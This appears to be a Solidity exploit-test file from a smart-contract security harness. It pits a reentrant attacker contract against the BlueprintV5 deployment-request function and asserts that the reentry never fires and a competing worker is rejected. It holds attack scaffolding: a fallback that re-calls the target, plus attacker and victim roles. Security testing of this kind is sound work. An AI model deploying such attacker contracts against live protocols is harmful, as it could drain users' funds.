// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "../MockERC721.sol";
import {BlueprintV5} from "../src/BlueprintV5.sol";
import {BlueprintCore} from "../src/BlueprintCore.sol";

contract ReentrantWorker_9001_L10_r1 {
    BlueprintV5 public blueprint;
    bytes32 public projectId;
    bytes32 public requestID;
    uint256 public reentryAttempts;
    bool public reentrySucceeded;

    constructor(BlueprintV5 _bp) {
        blueprint = _bp;
    }

    function attack(bytes32 _projectId, bytes32 _requestID) external {
        projectId = _projectId;
        requestID = _requestID;
        blueprint.submitDeploymentRequest(_projectId, _requestID);
    }

    fallback() external {
        reentryAttempts++;
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSelector(BlueprintCore.submitDeploymentRequest.selector, projectId, requestID)
        );
        reentrySucceeded = ok;
    }
}

contract Exploit_9001_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 pid = keccak256("neg-reentry-project");
        string memory proposal = "base64proposal";
        string memory url = "https://example.com";

        address victim = address(0xBEEF);
        _victim(victim);
        vm.prank(victim);
        bytes32 reqId = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, url);

        ReentrantWorker_9001_L10_r1 worker = new ReentrantWorker_9001_L10_r1(blueprint);
        _attacker(address(worker));
        _protocol(address(blueprint));

        worker.attack(pid, reqId);

        (BlueprintCore.Status status, address deployWorker) = blueprint.requestDeploymentStatus(reqId);
        assertEq(uint256(status), uint256(BlueprintCore.Status.Pickup), "status should be Pickup");
        assertEq(deployWorker, address(worker), "deployWorkerAddr should be attacker");
        assertEq(worker.reentryAttempts(), 0, "no callback should have occurred");

        vm.prank(address(0xCAFE));
        vm.expectRevert("requestID already picked by another worker, try a different requestID");
        blueprint.submitDeploymentRequest(pid, reqId);
    }
}
